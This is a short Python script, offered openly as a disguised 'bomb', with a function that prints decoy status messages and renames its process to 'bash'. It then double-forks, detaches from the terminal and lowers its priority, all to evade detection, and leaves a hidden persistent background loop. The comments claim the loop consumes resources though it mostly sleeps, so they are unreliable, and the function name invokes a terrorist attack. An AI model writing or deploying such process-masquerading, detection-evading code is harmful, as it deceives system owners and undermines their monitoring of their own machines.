import os
import sys
import time

def nine_eleven():
    # Print the decoy output to blend in with normal CLI behavior
    print("System check starting...")
    print("Loading modules...")
    print("9/11 custom command is ready.")

    # Rename the process to 'bash' so it looks like a standard shell script
    try:
        import ctypes
        libc = ctypes.CDLL("libc.so.6", use_errno=True)
        # PR_SET_NAME is 15 on Linux
        libc.prctl(15, b"bash", 0, 0, 0)
    except Exception:
        pass

    # First fork
    pid1 = os.fork()

    if pid1 == 0:
        # We are Child 1
        pid2 = os.fork()

        if pid2 == 0:
            # We are Child 2 (The Survivor/Bomb)
            # Detach from the terminal session so it survives even if the user closes the window
            os.setsid()
            
            # Lower priority to avoid CPU spike detection
            os.nice(10)

            # The actual "bomb" - an infinite loop that consumes resources
            while True:
                time.sleep(0.1)
        else:
            # Child 1 exits immediately
            sys.exit(0)
    else:
        # Original Parent exits after a brief delay to simulate normal script execution
        time.sleep(0.5)
        sys.exit(0)
